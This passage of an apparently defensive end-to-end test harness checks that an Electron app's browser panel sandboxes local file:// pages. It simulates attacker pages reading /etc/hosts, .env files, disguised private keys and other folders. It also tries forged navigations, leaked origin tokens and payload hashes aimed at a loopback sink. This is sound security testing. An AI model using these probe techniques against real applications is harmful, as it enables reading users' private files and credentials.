  check('B XHR to the same file by its file:// address fails', blocked(r.B_xhrSiblingAbsolute), r.B_xhrSiblingAbsolute);
  check('C an iframe of file:///etc/hosts cannot be read', blocked(r.C_iframeEtcHosts), r.C_iframeEtcHosts);
  check('D a dot file inside the folder (.env) is not served', blocked(r.D_dotFileInside), r.D_dotFileInside);
  check('E nothing the page read reaches another origin (POST blocked, the sink saw no request)', blocked(r.E_postOut) && hits.length === 0, { post: r.E_postOut, hits });

  step('the report still renders');
  check('its own css applies', r.render?.css === 'rgb(1, 2, 3)', r.render);
  check('its own module script (and the module it imports) ran', r.render?.mod === 42, r.render);
  check('its own image loads', r.render?.img === 7, r.render);
  check('its own data file reads', typeof r.own_data === 'string' && r.own_data.startsWith('READ {"rows":3}'), r.own_data);
  const tabs = await run.main.eval(`__idxWindows.browserState(${JSON.stringify(proj.id)}).tabs.map((t) => t.url)`);
  check('the panel address still shows the file path (file://)', tabs.includes(PAGE_URL), tabs);

  // IDX-1357: pages, frames and an image from other folders.
  step('open the embed report');
  await run.main.eval(`(() => { const { app, webContents } = process.mainModule.require('electron'); const log = globalThis.__elpConsole = [];
    const watch = (wc) => wc.on('console-message', (e) => { log.push({ page: wc.getURL(), frame: e.frame ? e.frame.url : '', level: e.level, message: String(e.message).slice(0, 400) }); });
    webContents.getAllWebContents().forEach(watch); app.on('web-contents-created', (_e, wc) => watch(wc)); return true; })()`);
  await M.eval(`window.__idxTest.prefs.getState().update({ browserStart: '', linkMode: 'panel' })`);
  await M.eval(`(() => { if (!document.querySelector('[data-testid=native-view-host]')) document.querySelector('button[data-panel-toggle="browser"]')?.click(); return true; })()`);
  await until('browser panel shown', () => M.eval(`!!document.querySelector('[data-testid=native-view-host]')`), 5000).catch(() => log('browser panel not shown'));
  await M.eval(`window.idx.browser.open(${JSON.stringify(proj.id)}, ${JSON.stringify(EMBED_URL)})`);
  const framesOf = (title) => run.main.eval(`(async () => { const { webContents } = process.mainModule.require('electron');
    const w = webContents.getAllWebContents().find((x) => x.getTitle() === ${JSON.stringify(title)}); if (!w) return null;
    return Promise.all(w.mainFrame.framesInSubtree.map(async (f) => { let d = 0; for (let p = f.parent; p; p = p.parent) d++;
      const text = await f.executeJavaScript('document.body ? document.body.innerText.trim().slice(0, 300) : ""').catch((e) => 'ERR ' + e.message);
      return { name: f.name, depth: d, url: f.url, origin: f.origin, text }; })); })()`);
  const WANT = ['ALPHA-OK', 'BETA-OK', 'GAMMA-OK', 'DELTA-OK', 'EPSILON-OK'];
  let frames = null;
  const t0 = Date.now();
  while (Date.now() - t0 < 15000) {
    frames = await framesOf('Embed report').catch(() => null);
    if (frames && WANT.every((m) => frames.some((f) => f.text.includes(m)))) break;
    await new Promise((r) => setTimeout(r, 400));
  }
  log('embed frames:', JSON.stringify(frames, null, 1));
  const etarget = await until('embed page target', async () => (await (await fetch(`http://127.0.0.1:${PORTS.cdp}/json/list`)).json()).find((x) => x.type === 'page' && x.title === 'Embed report') ?? null, WAIT);
  const EP = await Cdp.open(etarget.webSocketDebuggerUrl);
  await until('embed probe defined', () => EP.eval('typeof window.__embedProbe === "object"'), WAIT);
  const er = await EP.eval('window.__embedProbe');
  log('embed probe:', JSON.stringify(er, null, 1));
  const frame = (name) => (frames ?? []).find((f) => f.name === name);
  const shows = (name, mark) => !!frame(name)?.text.includes(mark);

  step('embedded pages from other folders render');
  check('a a frame by file:// address from another folder renders its page', shows('a-file-url', 'ALPHA-OK'), frame('a-file-url'));
  check('b a frame by a climbing relative path (../../sites/beta) renders its page', shows('b-climbing', 'BETA-OK'), frame('b-climbing'));
  check('c a nested frame (alpha frames gamma, a third folder) renders', shows('nested-gamma', 'GAMMA-OK') && frame('nested-gamma')?.depth === 2, frame('nested-gamma'));
  check('d an image from another folder by file:// address displays at its natural size (40x30)', er?.pic?.w === 40 && er?.pic?.h === 30, er?.pic);
  check('e a frame built by script from a file:// string renders', shows('e-script-built', 'DELTA-OK'), frame('e-script-built'));
  check('g a frame built from a JSON list of file:// addresses renders (no text rewriting)', shows('g-json-built', 'EPSILON-OK'), frame('g-json-built'));
  check('R4 the JSON is served as written (its file:// address unchanged)', typeof er?.jsonAsServed === 'string' && er.jsonAsServed.includes('"url":"file:///'), er?.jsonAsServed);
  check('R4 visible file:/// text stays as written', er?.visibleText === 'file:///Users/sam/secret/path.txt', er?.visibleText);
  check('R4 an inline script\'s file:/// string stays as written', er?.inlineJs === 'file:///etc/passwd', er?.inlineJs);
  check('a stylesheet from another folder applies', er?.themedColour === 'rgb(4, 5, 6)', er?.themedColour);
  const origins = ['a-file-url', 'b-climbing', 'nested-gamma', 'e-script-built', 'g-json-built'].map((n) => frame(n)?.origin ?? null);
  const reportOrigin = (frames ?? []).find((f) => f.depth === 0)?.origin ?? null;
  check('each embedded folder is its own origin (differs from the report and from each other)', !!reportOrigin && origins.every(Boolean) && new Set([...origins, reportOrigin]).size === origins.length + 1, { report: reportOrigin, origins });

  step('the report cannot read what it embeds');
  const blockedE = (v) => typeof v === 'string' && v.startsWith('BLOCKED');
  check('the report cannot read an embedded frame\'s document', blockedE(er?.readFrameDoc), er?.readFrameDoc);
  check('the image\'s pixels stay tainted (canvas getImageData throws)', blockedE(er?.canvasRead), er?.canvasRead);
  check('the image cannot be loaded with CORS (no grant)', blockedE(er?.corsImg), er?.corsImg);
  check('fetch of the image by file:// fails', blockedE(er?.fetchPicFile), er?.fetchPicFile);
  check('fetch of the image by a climbing relative path fails', blockedE(er?.fetchPicRel), er?.fetchPicRel);
  check('fetch of an embedded page by a climbing relative path fails', blockedE(er?.fetchFrameDoc), er?.fetchFrameDoc);
  check('fetch of a .txt in another folder fails', blockedE(er?.fetchTxtRel), er?.fetchTxtRel);
  check('XHR of a .json in another folder fails', blockedE(er?.xhrJsonRel), er?.xhrJsonRel);
  check('a script from another folder does not run (file:// and ../)', blockedE(er?.otherFolderScript), er?.otherFolderScript);
  check('a stylesheet from another folder cannot be read (cssRules throws)', blockedE(er?.readOtherSheet), er?.readOtherSheet);
  for (const [n] of refused) check(`refused frame ${n} shows nothing`, !!frame(n) && frame(n).text === '', frame(n));
  check('no frame anywhere holds a secret', !(frames ?? []).some((f) => SECRET_MARKS.some((m) => f.text.includes(m))));
  const consoleLog = await run.main.eval('globalThis.__elpConsole');
  writeFileSync(join(OUT, 'embed-results.json'), JSON.stringify({ loadedAs: etarget.url, frames, probe: er, console: consoleLog }, null, 2));
  log('console:', JSON.stringify(consoleLog.filter((c) => /embed|sites|notes|media|ssh/.test(c.page + c.frame + c.message)), null, 1));

  step('picture of the embed report');
  await M.eval(`document.documentElement.dataset.theme = 'dark'`);
  await run.main.eval(`__idxWindows.setBounds(${JSON.stringify(first.id)}, {x:0,y:0,width:2560,height:1440})`);
  await M.eval(`[...document.querySelectorAll('button')].find((b) => /^(close|dismiss)/i.test(b.getAttribute('aria-label') || '') && /New things are on/.test(b.closest('[role=status],[role=dialog],[role=alert],div')?.innerText || ''))?.click()`).catch(() => {});
  // The Reports list beside the Browser: open the embed report from it, as the person does.
  await M.eval(`(() => { const b = [...document.querySelectorAll('[role=list][aria-label=Reports] button')].find((x) => /^Embed report/.test((x.getAttribute('aria-label') || x.innerText || '').trim())); b?.click(); return !!b; })()`);
  await new Promise((r) => setTimeout(r, 1000));
  // Only the Reports pane beside the chat (the empty Browser pane closed), and its list folded, so the report gets the room.
  await M.eval(`document.querySelector('button[data-panel-toggle="browser"][aria-pressed="true"]')?.click()`);
  await M.eval(`document.querySelector('[data-testid=browser-reports] button[aria-label="Hide reports list"]')?.click()`);
  await new Promise((r) => setTimeout(r, 2500));
  const etab = (await run.main.eval(`__idxWindows.browserState(${JSON.stringify(proj.id)}).tabs`)).find((t) => /embed\/index\.html$/.test(t.url)) ?? null;
  await M.eval(`(async () => { const tabs = ${JSON.stringify(etab?.id ?? null)}; const s = tabs ? await window.idx.browser.snapshot(tabs).catch(() => null) : null; if (!s || !s.page || !s.page.src) return false; const i = document.createElement('img'); i.id = 'embed-proof'; i.src = s.page.src; Object.assign(i.style, { position: 'fixed', left: s.page.rect.x + 'px', top: s.page.rect.y + 'px', width: s.page.rect.width + 'px', height: s.page.rect.height + 'px', zIndex: 99999, pointerEvents: 'none' }); document.body.append(i); await i.decode().catch(() => {}); return true; })()`).catch(() => false);
  await M.shot(join(OUT, 'embed-report-2560-dark.png'));
  await M.eval(`document.getElementById('embed-proof')?.remove()`).catch(() => {});

  step('a link to another folder\'s page, clicked');
  // IDX-1360: a REAL click (the page cannot make one; a script .click() no longer opens another folder's page).
  await realClick(EP, '#lnk');
  EP.close();
  const BETA_URL = `${href(join(SITES, 'beta', 'index.html'))}?from=report#keep`; // same top-level tree: query and hash kept
  const linkTabs = await until('link opened beta', async () => {
    const urls = await run.main.eval(`__idxWindows.browserState(${JSON.stringify(proj.id)}).tabs.map((t) => t.url)`);
    return urls.includes(BETA_URL) ? urls : null;
  }, 8000).catch(() => run.main.eval(`__idxWindows.browserState(${JSON.stringify(proj.id)}).tabs.map((t) => t.url)`));
  check('f the address bar shows the clicked page\'s file:// address', Array.isArray(linkTabs) && linkTabs.includes(BETA_URL), linkTabs);
  const betaText = await until('beta page text', async () => { const f = await framesOf('BETA-OK').catch(() => null); return f?.[0]?.text.includes('BETA-OK') ? f[0] : null; }, 8000).catch(() => null);
  check('f the clicked page renders', !!betaText, betaText);

  step('a web page cannot frame or load local files');
  await M.eval(`window.idx.browser.open(${JSON.stringify(proj.id)}, ${JSON.stringify(`${SINK}/web.html?idx=`)} + encodeURIComponent(${JSON.stringify(frame('a-file-url')?.url || etarget.url)}))`);
  await until('web page loaded', async () => (await framesOf('Web page').catch(() => null))?.length >= 2 || null, WAIT).catch(() => null);
  await new Promise((r) => setTimeout(r, 1500));
  const wframes = (await framesOf('Web page').catch(() => null)) ?? [];
  const wimg = await run.main.eval(`(async () => { const { webContents } = process.mainModule.require('electron'); const w = webContents.getAllWebContents().find((x) => x.getTitle() === 'Web page'); return w ? w.executeJavaScript('({ a: document.getElementById("wpic").naturalWidth, b: (document.getElementById("wpic2") || {}).naturalWidth || 0 })') : null; })()`).catch(() => null);
  log('web frames:', JSON.stringify(wframes), JSON.stringify(wimg));
  check('a web page framing a local page by file:// gets nothing', !!wframes.find((f) => f.name === 'w-file') && !wframes.some((f) => /ALPHA-OK|GAMMA-OK/.test(f.text)), wframes);
  check('a web page framing an idx-page:// address it learned gets nothing', !!wframes.find((f) => f.name === 'w-idxpage') && wframes.find((f) => f.name === 'w-idxpage').text === '', wframes.find((f) => f.name === 'w-idxpage'));
  check('a web page cannot load a local image (file:// or idx-page://)', wimg && wimg.a === 0 && wimg.b === 0, wimg);
  check('nothing reached the loopback sink', hits.filter((h) => h.url !== '/favicon.ico').length === 0, hits);

  // IDX-1359: the reviewer's proofs. The owner opens the victim's page first (rule 3 b: its folder may then be embedded), so the
  // attacker can frame it and learn its token, the strongest version of finding 1.
  step('review proofs: an attacker report in another tree');
  await M.eval(`window.idx.browser.open(${JSON.stringify(proj.id)}, ${JSON.stringify(href(join(VICTIM, 'index.html')))})`);
  await until('victim page', async () => (await framesOf('acme').catch(() => null))?.length >= 1 || null, WAIT);
  await M.eval(`window.idx.browser.open(${JSON.stringify(proj.id)}, ${JSON.stringify(href(join(ATT, 'index.html')))})`);
  const atarget = await until('attacker page', async () => (await (await fetch(`http://127.0.0.1:${PORTS.cdp}/json/list`)).json()).find((x) => x.type === 'page' && x.title === 'Evil report') ?? null, WAIT);
  const AP = await Cdp.open(atarget.webSocketDebuggerUrl);
  await until('attacker probe', () => AP.eval('typeof window.__att === "object"'), WAIT);
  const ar = await AP.eval('window.__att');
  log('attacker probe:', JSON.stringify(ar, null, 1));
  entryToken = ar?.leakedToken ?? '';
  check('R1 setup: the victim page is framed and its token leaks through e.origin (as the reviewer found)', typeof ar?.leakedToken === 'string' && ar.leakedToken.startsWith('idx-page://'), ar?.leakedToken);
  check('R1 a <script src> with the leaked token does not run the victim folder\'s .js', ar?.leakedScript === 'error', ar?.leakedScript);
  check('R3 an image outside the allowed trees answers like a missing one (no existence or size oracle)', ar?.oracle?.passport === 'error' && ar?.oracle?.missingPng === 'error', ar?.oracle);
  check('R3 a stylesheet outside the allowed trees answers like a missing one', ar?.oracle?.pictureCss === 'error' && ar?.oracle?.missingCss === 'error', ar?.oracle);
  check('R3 a symlinked folder does not reach outside the tree (pics/ -> ~/Pictures/private)', ar?.oracle?.viaSymlinkDir === 'error', ar?.oracle);
  check('R6 a disallowed stylesheet\'s custom properties are not readable', ar?.cssVar === '', ar?.cssVar);
  check('R7 a hash-echo page under ~/Library cannot be framed: no script ran in its origin', Array.isArray(ar?.xss) && ar.xss.length === 0, ar?.xss);
  check('R4 the attacker page\'s visible text, inline JS and JSON stay as written', ar?.visible === 'file:///Users/sam/secret/path.txt' && ar?.inlineJs === 'file:///etc/passwd' && ar?.ownJson === '{"link":"file:///Users/sam/x.txt"}', { visible: ar?.visible, inlineJs: ar?.inlineJs, ownJson: ar?.ownJson });
  check('R8 a private key saved as .png in the page\'s own folder is not served', typeof ar?.disguisedPng === 'string' && !ar.disguisedPng.includes('KEY-PNG-A'), ar?.disguisedPng);
  const aframes = (await framesOf('Evil report').catch(() => null)) ?? [];
  check('R1/R7 no attacker frame holds a victim secret', !aframes.some((f) => /JS-SECRET-B|LIB-STATE-SECRET/.test(f.text)), aframes.map((f) => f.text.slice(0, 40)));
  // R5: pushState to another folder's path
  const VICTIM_INVOICE = href(join(VICTIM, 'invoice.html'));
  await AP.eval(`history.pushState(null, '', ${JSON.stringify(join(VICTIM, 'invoice.html'))}); location.href`);
  const tabUrls = () => run.main.eval(`__idxWindows.browserState(${JSON.stringify(proj.id)}).tabs.map((t) => t.url)`);
  const pushHeld = await hold('no spoofed address', async () => !(await tabUrls()).includes(VICTIM_INVOICE), 1500);
  check('R5 pushState to another folder\'s path does not make the tab show that file', pushHeld, await tabUrls());
  AP.close();

  step('review proofs: a web address never puts a local page on screen');
  const targetShown = async () => {
    const urls = await run.main.eval(`__idxWindows.browserState(${JSON.stringify(proj.id)}).tabs.map((t) => t.url)`);
    const titles = await run.main.eval(`(() => { const { webContents } = process.mainModule.require('electron'); return webContents.getAllWebContents().map((w) => w.getTitle()); })()`);
    return { urls: urls.filter((u) => /target\.html/.test(u)), titles: titles.filter((t) => /target-page/.test(t)) };
  };
  for (const kind of ['redir', 'redir-token', 'meta', 'link', 'form', 'form-post', 'location', 'open', 'file-link']) {
    await M.eval(`window.idx.browser.open(${JSON.stringify(proj.id)}, ${JSON.stringify(`${SINK}/entry/`)} + ${JSON.stringify(kind)})`);
    // held for the whole window: a refused entry never shows the page; an allowed one would within it
    const held = await hold(`entry ${kind} refused`, async () => { const x = await targetShown(); return x.urls.length === 0 && x.titles.length === 0; }, 2000);
    const t = { held, ...(await targetShown()) };
    check(`R2 web entry point "${kind}" does not reach the local page`, held && t.urls.length === 0 && t.titles.length === 0, t);
  }

  // IDX-1360 (review 2 of #1316): a page cannot drive another folder's page without a click.
  step('L2-1 a page cannot move the tab to another folder\'s page without a click');
  const ECHO = join(DOCS, 'echo.html');
  const l2hits = (tag) => hits.filter((h) => h.url.startsWith(`/l2/${tag}`)).map((h) => decodeURIComponent(h.url).slice(0, 140));
  const pageTab = async () => {
    const urls = await run.main.eval(`__idxWindows.browserState(${JSON.stringify(proj.id)}).tabs.map((t) => t.url)`);
    return { urls, echo: urls.filter((u) => /echo\.html|Library\/App/.test(u) && !u.endsWith('?owner=1')), internal: urls.filter((u) => u.startsWith('idx-page:') && /nav\.html|echo\.html|Library\/App/.test(u)) }; // (R5's pushState tab keeps its idx-page:// address on purpose)
  };
  const openNav = async () => {
    await M.eval(`window.idx.browser.open(${JSON.stringify(proj.id)}, ${JSON.stringify(NAV_URL)})`);
    const t = await until('nav page', async () => (await (await fetch(`http://127.0.0.1:${PORTS.cdp}/json/list`)).json()).filter((x) => x.type === 'page' && x.title === 'Nav attacker').pop() ?? null, WAIT);
    const C = await Cdp.open(t.webSocketDebuggerUrl);
    await until('nav page ready', () => C.eval('document.readyState === "complete"'), WAIT);
    return C;
  };
  // the docs folder's token, as a page learns one (postMessage e.origin): framing is refused from ~/Downloads, so the owner opens it once
  await M.eval(`window.idx.browser.open(${JSON.stringify(proj.id)}, ${JSON.stringify(`${href(ECHO)}?owner=1`)})`);
  const docsToken = await until('docs token', async () => (await run.main.eval(`(() => { const { webContents } = process.mainModule.require('electron'); const w = webContents.getAllWebContents().find((x) => x.getTitle() === 'docs-echo'); return w ? new URL(w.getURL()).host : null; })()`)) || null, WAIT);
  const lib = join(HOME, 'Library', 'App', 'index.html');
  const noClick = {
    location: `location.href = ${JSON.stringify(R + ECHO)} + '?q=1#' + ${JSON.stringify(L2_PAY('location'))}`,
    detachedAnchorScriptGesture: `const a = document.createElement('a'); a.href = ${JSON.stringify(R + ECHO)} + '#' + ${JSON.stringify(L2_PAY('detached'))}; a.click()`,
    fileUrl: `location.href = ${JSON.stringify(href(ECHO))} + '#' + ${JSON.stringify(L2_PAY('file'))}`,
    learnedToken: `location.href = ${JSON.stringify(`idx-page://${docsToken}${pathToFileURL(ECHO).pathname}`)} + '#' + ${JSON.stringify(L2_PAY('token'))}`,
    windowOpen: `window.open(${JSON.stringify(R + ECHO)} + '#' + ${JSON.stringify(L2_PAY('open'))})`,
    replace: `location.replace(${JSON.stringify(R + ECHO)} + '#' + ${JSON.stringify(L2_PAY('replace'))})`,
    library: `location.href = ${JSON.stringify(R + lib)} + '#' + ${JSON.stringify(L2_PAY('library'))}`,
  };
  const tagOf = { location: 'location', detachedAnchorScriptGesture: 'detached', fileUrl: 'file', learnedToken: 'token', windowOpen: 'open', replace: 'replace', library: 'library' };
  for (const [name, js] of Object.entries(noClick)) {
    const C = await openNav();
    // userGesture: the script runs as if the person had just acted (what the reviewer tried); only a real click on the link counts
    await C.send('Runtime.evaluate', { expression: js, userGesture: true });
    const held = await hold(`${name} refused`, async () => (await pageTab()).echo.length === 0, 2500);
    const tab = await pageTab();
    const stayed = await C.eval('location.pathname.endsWith("/nav.html") && document.title === "Nav attacker"').catch(() => false);
    C.close();
    check(`L2-1 no click (${name}): the tab does not move to the other folder's page and no script runs there`, held && stayed && l2hits(tagOf[name]).length === 0, { held, stayed, hits: l2hits(tagOf[name]), tab: tab.echo });
    check(`L2-5 after the refused navigation (${name}) the tab shows the page it stayed on as file://`, tab.urls.includes(NAV_URL) && tab.internal.length === 0, tab.urls);
  }

  step('L2-1 a real click on a link to another folder\'s page opens it, without the query and hash');
  {
    const C = await openNav();
    const l23 = await C.eval('window.__l23');
    await realClick(C, '#cross');
    C.close();
    const ECHO_URL = href(ECHO);
    const opened = await until('clicked docs page', async () => { const t = await pageTab(); return t.urls.includes(ECHO_URL) ? t : null; }, 8000).catch(() => null);
    // held: a payload that ran would reach the sink within it
    const quiet = await hold('no payload ran', async () => l2hits('click').length === 0, 1500);
    check('L2-1 clicked: the other folder\'s page opens (its file:// address, no query or hash)', !!opened, opened ?? (await pageTab()).urls);
    check('L2-1 clicked: the payload hash never reached it (no script ran, nothing read, the sink saw nothing)', quiet && l2hits('click').length === 0, l2hits('click'));
    // the design explorer's "open ↗": target=_blank, real click: opens in this tab, same rules
    const C2 = await openNav();
    const before = (await pageTab()).urls.filter((u) => u === ECHO_URL).length;
    await realClick(C2, '#blank');
    C2.close();
    const openedBlank = await until('target=_blank docs page', async () => { const t = await pageTab(); return t.urls.filter((u) => u === ECHO_URL).length > before ? t : null; }, 8000).catch(() => null);
    const quietBlank = await hold('no payload ran (target=_blank)', async () => l2hits('blank').length === 0, 1500);
    check('L2-1 a real click on a target=_blank link to a local page opens it, its payload hash dropped', !!openedBlank && quietBlank && l2hits('blank').length === 0, { tab: openedBlank?.urls ?? (await pageTab()).urls, hits: l2hits('blank') });

    step('L2-3 addresses set by script outside the document');
    log('L2-3:', JSON.stringify(l23));
    check('L2-3 a never-added new Image() with a file:// address loads (11x13)', l23?.detachedNewImage === 'load 11x13', l23);
    check('L2-3 an element given its file:// address before it is added loads', l23?.builtDetachedThenAdded === 'load 11x13', l23);
    check('L2-3 an image in an open shadow root (src set by script) loads', l23?.shadowRootProperty === 'load 11x13', l23);
    check('L2-3 an image in an open shadow root (from markup) loads', l23?.shadowRootMarkup === 'load 11x13', l23);
    check('L2-3 an image in a srcdoc frame (the preload runs in frames that inherit the page\'s origin) loads', l23?.srcdocMarkup === 'load 11x13', l23);
  }
  check('L2-1 nothing any proof sent reached the sink', hits.filter((h) => h.url.startsWith('/l2/')).length === 0, hits.filter((h) => h.url.startsWith('/l2/')));
} catch (err) {
  check('harness ran to the end', false, String(err?.stack ?? err).slice(0, 600));
  if (run) log('app output tail:', run.output().slice(-1500));
} finally {
  stop();
  if (run) await run.close();
  sink.close();
}
writeFileSync(join(OUT, 'local-page-scope-check.json'), JSON.stringify(list, null, 2));
const passed = list.filter((x) => x.ok).length;
log(`${passed}/${list.length} passed — results in ${OUT}`);
process.exit(passed === list.length && list.length > 0 ? 0 : 1);
